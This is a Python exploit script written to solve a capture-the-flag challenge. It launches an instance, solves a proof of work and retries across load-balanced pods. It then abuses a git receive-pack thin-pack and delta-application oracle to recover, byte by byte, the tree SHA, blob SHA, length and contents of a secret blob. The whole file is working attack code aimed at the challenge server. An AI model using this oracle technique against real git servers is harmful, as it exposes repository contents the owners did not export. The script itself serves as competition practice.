#!/usr/bin/env python3
"""thin-ice remote solve (nxt00).

Launches a kCTF instance, then walks commit -> tree -> blob -> flag using the
receive-pack thin-pack connectivity oracle.

Remote transport notes (measured 2026-11-21):
  * challs.glacierctf.com:13360 is a load balancer over 8 pods. Only the pod
    that hosts *our* instance id exports the repo; the other 7 answer
    "ERR access denied or repository not exported" (~0.5s). Roughly 1/6
    connections hit, and ~1/5 are reset by the LB. Every request therefore has
    to be fanned out and retried.
  * The daemon answers a receive-pack push with
        <pktline unpack ok|unpack <err>>  <pktline ok|ng <ref> <reason>>*  0000
    and then closes the socket. A miss (ERR) is a single pktline with no flush,
    terminated by EOF. So the reader must (a) stop the moment a complete
    pkt-line stream ending in a flush has arrived, and (b) treat EOF as done.
    The previous version never stopped early, so every *miss* batch blocked for
    the whole socket timeout -> the fan-out stalled.
  * The instance TTL is 600 s.
"""
import sys, os, re, time, socket, threading, hashlib, traceback
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import pow as powmod
from githarness import pkt, make_obj, make_pack
from solve import Oracle, COMMIT_LEN, HEXD, delta, ins, osha, cmdline

HOST = 'challs.glacierctf.com'
PORT = 13372
DIR = os.path.dirname(os.path.abspath(__file__))
T0 = time.time()


def log(*a):
    print('[%6.1fs]' % (time.time() - T0), *a, flush=True)


# --------------------------------------------------------------------------
# transport
# --------------------------------------------------------------------------
def done_pkt(buf: bytes, mode: str) -> bool:
    """Decide whether buf already holds the complete response.

    A receive-pack session sends TWO flush-terminated pkt-line sections on the
    same connection: the ref advertisement, then the report-status. So the
    naive "ends with a flush" test fires after the *advertisement* and we would
    never read the report. For mode='push' we therefore require a flush that
    comes AFTER a pkt-line containing 'unpack' (only the report has one); for
    mode='adv' a single complete section is enough.
    """
    i = 0
    flushes = 0
    seen_unpack = False
    flush_after_unpack = False
    while i + 4 <= len(buf):
        try:
            n = int(buf[i:i + 4], 16)
        except ValueError:
            return False
        if n == 0:
            flushes += 1
            if seen_unpack:
                flush_after_unpack = True
            i += 4
            continue
        if n < 4 or i + n > len(buf):
            return False
        if b'unpack ' in buf[i + 4:i + n]:
            seen_unpack = True
        i += n
    if i != len(buf):
        return False
    if mode == 'adv':
        return flushes >= 1
    return flush_after_unpack


class Remote:
    def __init__(self, url, fanout=16):
        hp, path = url.split('/', 1)
        self.hostport = hp
        self.host, port = hp.rsplit(':', 1)
        self.port = int(port)
        self.req = pkt(('git-receive-pack /%s\0host=%s\0' % (path, hp)).encode())
        self.fanout = fanout
        self.n_conn = self.n_hit = self.n_err = self.n_reset = 0
        self._lk = threading.Lock()

    # -- one raw attempt ----------------------------------------------------
    def _once(self, payload, timeout, mode, first_byte=3.0):
        """One connection attempt. Returns whatever bytes arrived.

        first_byte: a live pod always sends the ref advertisement immediately
        (before it even reads our pack), so if *nothing at all* has arrived
        after this many seconds the connection is dead (LB accepted but never
        routed) -- bail instead of sitting on it for the full timeout, which
        would stall the whole fan-out batch.
        """
        buf = b''
        try:
            s = socket.create_connection((self.host, self.port), timeout=8)
        except Exception:
            with self._lk:
                self.n_reset += 1
            return b''
        with self._lk:
            self.n_conn += 1
        try:
            s.sendall(self.req + payload)
            deadline = time.time() + timeout
            fb_deadline = time.time() + first_byte
            s.settimeout(2.0)
            while time.time() < deadline:
                try:
                    d = s.recv(1 << 16)
                except socket.timeout:
                    if done_pkt(buf, mode):
                        break
                    if not buf and time.time() > fb_deadline:
                        break
                    continue
                if not d:                       # EOF: response complete
                    break
                buf += d
                if done_pkt(buf, mode):         # complete report -> done
                    break
        except Exception:
            pass
        finally:
            try:
                s.close()
            except Exception:
                pass
        return buf

    # -- fan out until one connection reaches our pod -----------------------
    def _fan(self, payload, ok, timeout, mode, batches=80):
        for _ in range(batches):
            box = []
            ev = threading.Event()
            lk = threading.Lock()
            left = [self.fanout]

            def worker():
                r = self._once(payload, timeout, mode)
                if ok(r):
                    with lk:
                        box.append(r)
                    ev.set()
                    return
                with lk:
                    left[0] -= 1
                    if left[0] == 0:
                        ev.set()

            ts = [threading.Thread(target=worker, daemon=True)
                  for _ in range(self.fanout)]
            for t in ts:
                t.start()
            ev.wait(timeout + 8)
            if box:
                with self._lk:
                    self.n_hit += 1
                return box[0]
        raise RuntimeError('fan: no backend hit in %d batches' % batches)

    def push(self, payload, timeout=60):
        return self._fan(payload,
                         lambda r: b'unpack ' in r and b'access denied' not in r,
                         timeout, 'push')

    def advertise(self, timeout=15):
        return self._fan(b'', lambda r: b'refs/heads/main' in r,
                         timeout, 'adv', batches=40)

    def stats(self):
        return 'conns=%d hits=%d err/reset=%d' % (
            self.n_conn, self.n_hit, self.n_reset)


# --------------------------------------------------------------------------
# oracle with the two expensive phases tightened up
# --------------------------------------------------------------------------
class FastOracle(Oracle):
    @staticmethod
    def _hits(s, meta):
        """One pass over the report instead of one regex scan per ref (the
        phase-B/D reports carry 4000-5000 refs and are ~250 KB)."""
        declined = set(re.findall(r'ng (refs/heads/\S+) hook declined', s))
        return {i: c for ref, i, c in meta if ref in declined}

    def read_tree_blob_sha(self, tree_hex, positions=range(16, 36)):
        """Tree object -> the 20 raw bytes of the flag blob's SHA (offsets
        16..35 of a 36-byte tree).  NOTE: this field is BINARY, not hex text,
        so the charset must be all 256 byte values.  (A 16-value charset only
        matches when the secret byte happens to be < 16 -- it silently
        recovers a single nibble and nothing else.)"""
        def mk(i, _):
            pre = b"160000 s%d\0" % i
            return pre, b'\x11' * 19
        got = self.read_bytes(tree_hex, 36, list(positions), list(range(256)),
                              mk, b'tree', 'B')
        return bytes(got.get(i, 0) for i in positions)

    def blob_length(self, blob_hex, lo=1, hi=220, par=4):
        """delta applies iff declared src_size == real size -> exact oracle.
        Probe `par` lengths concurrently; every probe is a separate, read-only
        push (the update hook declines everything), so no interference."""
        base = bytes.fromhex(blob_hex)

        def probe(n):
            last = None
            for _ in range(3):
                try:
                    o = make_obj(7, delta(n, 1, ins(b'x')), base=base)
                    new = osha(b'blob', b'x')
                    s = self._run([o], [cmdline('0' * 40, new, 'refs/heads/LEN')], 'L')
                    return ('unpack ok' in s), n
                except Exception as e:      # transport hiccup -> retry
                    last = e
            raise last

        n = lo
        while n <= hi:
            chunk = list(range(n, min(n + par, hi + 1)))
            res = [None] * len(chunk)

            def w(k, v):
                try:
                    res[k] = probe(v)
                except Exception as e:
                    res[k] = ('EXC', v, repr(e))

            ts = [threading.Thread(target=w, args=(k, v))
                  for k, v in enumerate(chunk)]
            for t in ts:
                t.start()
            for t in ts:
                t.join()
            log('    len scan %s -> %s' % (chunk, [r[0] for r in res]))
            for r in res:
                if r and r[0] is True:
                    self.log('[+] blob length = %d' % r[1])
                    return r[1]
            for r in res:
                if r and r[0] == 'EXC':
                    raise RuntimeError('length probe transport failure: %s' % (r,))
            n += par
        raise RuntimeError('length not found in [%d,%d]' % (lo, hi))


# --------------------------------------------------------------------------
# launcher
# --------------------------------------------------------------------------
def connect_pow():
    s = socket.create_connection((HOST, PORT), timeout=25)
    buf = b''
    while b'Solution? ' not in buf:
        d = s.recv(4096)
        if not d:
            raise SystemExit('EOF pow')
        buf += d
    chal = re.search(rb'\) solve (\S+)', buf).group(1).decode()
    s.sendall(powmod.solve_challenge(chal).encode() + b'\n')
    b2 = b''
    while b'Correct' not in b2:
        d = s.recv(4096)
        if not d:
            raise SystemExit('EOF correct')
        b2 += d
    return s


def launch_instance():
    s = connect_pow()
    time.sleep(0.5)
    s.sendall(b'\n')
    s.settimeout(120)
    buf = b''
    while b'seconds to solve it' not in buf:
        d = s.recv(4096)
        if not d:
            raise SystemExit('EOF launch: %r' % buf)
        buf += d
    url = re.search(rb'git://(\S+?)\x1b', buf).group(1).decode()
    return s, url


# --------------------------------------------------------------------------
def main():
    launcher, url = launch_instance()
    log('[+] instance:', url)
    r = Remote(url, fanout=16)

    ad = r.advertise()
    commit = re.search(rb'([0-9a-f]{40}) refs/heads/main', ad).group(1).decode()
    log('[+] commit = %s (COMMIT_LEN=%d)  %s' % (commit, COMMIT_LEN, r.stats()))

    raw = {}
    o = FastOracle(r.push, log=lambda *a: log(*a))

    # ---- Phase A: commit object -> tree SHA (offsets 5..44) --------------
    tree = ''
    for L in [COMMIT_LEN, COMMIT_LEN + 1, COMMIT_LEN - 1, COMMIT_LEN + 2, COMMIT_LEN - 2]:
        tree = o.read_commit_tree_sha(commit, range(5, 45), L)
        log('[A] commit_len=%d tree=%s' % (L, tree))
        if '?' not in tree:
            break
    if '?' in tree:
        raise SystemExit('phase A failed: %s' % tree)
    log('[+] tree sha = %s   %s' % (tree, r.stats()))

    # ---- Phase B: tree object -> flag blob SHA (offsets 16..35) ----------
    blob = o.read_tree_blob_sha(tree).hex()
    log('[+] blob sha = %s   %s' % (blob, r.stats()))

    # ---- Phase C: blob length -------------------------------------------
    n = o.blob_length(blob)
    log('[+] blob length = %d   %s' % (n, r.stats()))

    # ---- Phase D: blob content ------------------------------------------
    flag = o.read_blob(blob, n, list(range(n)))
    log('[+] FLAG = %r' % flag)

    out = os.path.join(DIR, 'FLAG.txt')
    with open(out, 'wb') as f:
        f.write(flag)
    log('[+] wrote %s   %s' % (out, r.stats()))

    # stop the instance politely
    try:
        launcher.sendall(b'\n')
    except Exception:
        pass


if __name__ == '__main__':
    try:
        main()
    except Exception:
        traceback.print_exc()
        raise
